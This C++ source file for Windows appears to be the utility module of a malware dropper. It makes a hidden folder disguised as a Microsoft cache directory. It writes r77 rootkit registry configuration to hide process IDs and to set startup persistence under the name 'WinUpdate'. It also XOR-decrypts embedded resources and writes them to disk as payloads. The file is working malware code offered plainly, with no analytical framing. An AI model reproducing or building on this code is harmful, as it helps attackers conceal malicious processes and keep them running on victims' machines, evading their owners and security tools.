#include "utils.h"
#include "xor_key.h"
#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>

#pragma comment(lib, "shell32.lib")

std::wstring GetWorkDirectory() {
    wchar_t path[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_COMMON_APPDATA, NULL, 0, path))) {
        std::wstring workDir = std::wstring(path) + L"\\Microsoft\\Windows\\Caches";
        CreateDirectoryW(workDir.c_str(), NULL);
        SetFileAttributesW(workDir.c_str(), FILE_ATTRIBUTE_HIDDEN);
        return workDir;
    }
    std::wstring fallback = L"C:\\ProgramData\\Microsoft\\Windows\\Caches";
    CreateDirectoryW(fallback.c_str(), NULL);
    SetFileAttributesW(fallback.c_str(), FILE_ATTRIBUTE_HIDDEN);
    return fallback;
}

bool IsUserAdmin() {
    BOOL b;
    SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;
    PSID AdministratorsGroup;
    b = AllocateAndInitializeSid(&NtAuthority, 2, SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &AdministratorsGroup);
    if (b) {
        CheckTokenMembership(NULL, AdministratorsGroup, &b);
        FreeSid(AdministratorsGroup);
    }
    return (bool)b;
}


bool SetR77StartupPersistence(const std::wstring& payloadPath) {
    HKEY hKey;
    LSTATUS status = RegCreateKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\$77config\\startup",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hKey, NULL);
    if (status != ERROR_SUCCESS) return false;

    status = RegSetValueExW(hKey, L"WinUpdate", 0, REG_SZ,
                            (const BYTE*)payloadPath.c_str(),
                            (DWORD)((payloadPath.length() + 1) * sizeof(wchar_t)));
    RegCloseKey(hKey);
    return (status == ERROR_SUCCESS);
}

bool ClearHiddenPIDs() {
    HKEY hKey;
    LSTATUS status = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\$77config\\pid",
        0, KEY_ALL_ACCESS, &hKey);
    if (status == ERROR_FILE_NOT_FOUND) return true;
    if (status != ERROR_SUCCESS) return false;

    DWORD index = 0;
    wchar_t valueName[256];
    DWORD valueNameSize;
    while (true) {
        valueNameSize = 256;
        LONG res = RegEnumValueW(hKey, index, valueName, &valueNameSize, NULL, NULL, NULL, NULL);
        if (res == ERROR_NO_MORE_ITEMS) break;
        if (res == ERROR_SUCCESS) RegDeleteValueW(hKey, valueName);
        index++;
    }
    RegCloseKey(hKey);
    return true;
}

bool AddHiddenPID(DWORD pid) {
    HKEY hKey;
    LSTATUS status = RegCreateKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\$77config\\pid",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hKey, NULL);
    if (status != ERROR_SUCCESS) return false;

    wchar_t name[64];
    swprintf_s(name, L"pid_%llu", GetTickCount64());
    RegSetValueExW(hKey, name, 0, REG_DWORD, (const BYTE*)&pid, sizeof(DWORD));
    RegCloseKey(hKey);
    return true;
}

bool SetHiddenPIDs(const std::vector<DWORD>& pids) {
    if (!ClearHiddenPIDs()) return false;
    for (DWORD pid : pids) {
        if (!AddHiddenPID(pid)) return false;
    }
    return true;
}

bool EncryptDecryptBuffer(BYTE* buffer, size_t size, const BYTE* key, size_t keySize) {
    if (!buffer || !key || keySize == 0) return false;
    for (size_t i = 0; i < size; i++) buffer[i] ^= key[i % keySize];
    return true;
}

bool DecryptResourceToMemory(DWORD resId, DWORD* outSize, LPVOID* outBuffer) {
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(resId), MAKEINTRESOURCEW(10));
    if (!hRes) return false;
    HGLOBAL hData = LoadResource(NULL, hRes);
    DWORD size = SizeofResource(NULL, hRes);
    void* rawData = LockResource(hData);
    if (!rawData) return false;

    BYTE* buffer = (BYTE*)HeapAlloc(GetProcessHeap(), 0, size);
    if (!buffer) return false;
    memcpy(buffer, rawData, size);

    if (!EncryptDecryptBuffer(buffer, size, g_XorKey, g_XorKeySize)) {
        HeapFree(GetProcessHeap(), 0, buffer);
        return false;
    }
    *outSize = size;
    *outBuffer = buffer;
    return true;
}

bool WriteDecryptedResourceToFile(DWORD resId, const wchar_t* filePath) {
    DWORD size;
    LPVOID decrypted;
    if (!DecryptResourceToMemory(resId, &size, &decrypted)) return false;
    HANDLE hFile = CreateFileW(filePath, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        HeapFree(GetProcessHeap(), 0, decrypted);
        return false;
    }
    DWORD written;
    BOOL success = WriteFile(hFile, decrypted, size, &written, NULL);
    CloseHandle(hFile);
    HeapFree(GetProcessHeap(), 0, decrypted);
    return success && (written == size);
}

bool WriteRawResourceToFile(DWORD resId, const wchar_t* filePath) {
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(resId), MAKEINTRESOURCEW(10));
    if (!hRes) return false;
    HGLOBAL hData = LoadResource(NULL, hRes);
    DWORD size = SizeofResource(NULL, hRes);
    void* data = LockResource(hData);
    if (!data) return false;

    HANDLE hFile = CreateFileW(filePath, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;
    DWORD written;
    BOOL success = WriteFile(hFile, data, size, &written, NULL);
    CloseHandle(hFile);
    return success && (written == size);
}